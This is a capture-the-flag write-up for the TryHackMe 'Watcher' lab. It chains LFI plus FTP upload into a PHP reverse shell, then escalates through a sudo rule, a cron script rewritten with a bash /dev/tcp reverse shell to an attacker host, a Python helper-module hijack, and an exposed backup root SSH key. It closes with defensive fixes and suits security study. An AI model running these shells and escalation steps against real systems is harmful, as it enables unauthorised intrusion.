# Watcher — TryHackMe (Medium)

**Techniques:** LFI + RCE via a hidden path, FTP upload-then-LFI shell
drop, sudo misconfiguration (NOPASSWD ALL to another user), cron job
hijack, whitelist bypass via an unvalidated helper function, exposed
backup SSH key

## Overview

A long chain of pivots across five different users. A Jekyll site hides
an LFI/RCE-capable endpoint behind a path revealed in `robots.txt`, which
also leaks FTP credentials. Combining writable FTP with the LFI gets a
shell. From there a wide-open sudo rule, a writable cron script, a
Python "whitelist" that's trivially bypassed through an unvalidated
helper import, and finally an exposed root SSH key in a backup directory
chain together to full root.

## Recon

```bash
nmap -sC -sV -Pn 10.114.145.147
```

```
21/tcp open  ftp   vsftpd 3.0.5
22/tcp open  ssh   OpenSSH 8.2p1
80/tcp open  http  Apache 2.4.41 — Jekyll site "Corkplacemats"
```

Anonymous FTP login doesn't return anything useful on its own.

```bash
nikto -h http://10.114.145.147
```

Flags a possible LFI/RCE endpoint. `robots.txt` reveals hidden paths,
one of which leaks a flag and FTP credentials directly:

![robots.txt hidden paths](images/robots-hidden-paths.png)
![Leaked FTP credentials](images/ftp-creds-leak.png)

```
ftpuser:[REDACTED]
```

```bash
cat flag_2.txt
```

```
FLAG{[REDACTED]}
```

## Combining FTP Upload with LFI

The FTP account can write to a directory the web app can include via its
LFI parameter:

![FTP upload capability](images/ftp-upload-dir.png)

```bash
nano woke.php
# full pentestmonkey PHP reverse shell content
```

```
ftp> cd files
ftp> put woke.php
```

Triggering it through the LFI parameter:

```bash
curl 'http://10.114.145.147/post.php?post=../../../../home/ftpuser/ftp/files/w0ke.php'
```

**Why this works:** the LFI include has no restriction on what it can
pull in, and a separate service (FTP) gives write access to a path
reachable by that include, chaining an otherwise read-only bug into full
RCE.

## Sudo: www-data to toby

```bash
sudo -l
```

```
User www-data may run the following commands on ip-10-114-145-147:
    (toby) NOPASSWD: ALL
```

```bash
sudo -u toby bash
```

```bash
cat flag_4.txt
```

```
FLAG{[REDACTED]}
```

## Cron Job: toby to mat

```bash
cat note.txt
cat /etc/crontab
```

```
*/1 * * * * mat /home/toby/jobs/cow.sh
```

A script `toby` can write to, run every minute as `mat`:

```bash
echo '#!/bin/bash\nbash -i >& /dev/tcp/<attacker-ip>/5555 0>&1' > cow.sh
```

```bash
nc -lvnp 5555
```

```
mat@ip-10-114-145-147:~$
```

```bash
cat flag_5.txt
```

```
FLAG{[REDACTED]}
```

## Whitelist Bypass: mat to will

```bash
cat scripts/will_script.py
```

```python
from cmd import get_command

cmd = get_command(sys.argv[1])
whitelist = ["ls -lah", "id", "cat /etc/passwd"]

if cmd not in whitelist:
    exit()

os.system(cmd)
```

The whitelist check happens after `get_command()` already ran, and that
function comes from a local `cmd.py` module `mat` can write to directly.
Overwriting the helper function bypasses the check entirely, since
`os.system()` never even needs to run for the attacker's code to execute:

```bash
printf 'import os\n\ndef get_command(num):\n    os.system("/bin/bash -i")\n    return "id"\n' > cmd.py
```

Running `will_script.py` now drops a shell as `will` before the whitelist
logic ever gets a chance to matter.

**Why this works:** validating a command against a whitelist is pointless
if the thing generating that command is itself attacker-controlled. The
check happened on the output of a function, not on anything actually
trusted.

## Root: Exposed Backup Key

```bash
cd /opt/backups
ls -la
```

```
key.b64
```

```bash
base64 -d key.b64 > /tmp/key
chmod 600 /tmp/key
ssh -tt -o StrictHostKeyChecking=no root@localhost -i /tmp/key
```

```
whoami
root
```

```bash
cat /root/flag_7.txt
```

```
FLAG{[REDACTED]}
```

## Remaining Flags (picked up along the way)

```bash
cat flag_6.txt
```

```
FLAG{[REDACTED]}
```

```
http://10.114.145.147/flag_1.txt
```

```
FLAG{[REDACTED]}
```

```bash
find / -name "flag_3.txt" 2>/dev/null
cat /var/www/html/more_secrets_a9f10a/flag_3.txt
```

```
FLAG{[REDACTED]}
```

## Fix It

- Don't list sensitive paths in `robots.txt`, it tells attackers exactly
  where to look.
- Restrict LFI-capable include parameters to a strict allowlist of local
  files, and never let a separate write primitive (FTP, uploads) land in
  a path the include can reach.
- `NOPASSWD: ALL` to another user is a full account takeover rule, scope
  sudo access to specific commands only.
- Any script run by cron (or sudo) as a different user must not be
  writable by the lower-privileged account that triggers it.
- A whitelist check is worthless if any part of the input pipeline
  (including imported helper code) is attacker-controlled. Validate the
  actual command that will run, from a source the user cannot modify.
- Never store private keys, even base64-"encoded", in a shared or
  broadly-readable backup location. Treat backups containing key material
  with the same access controls as the keys themselves.
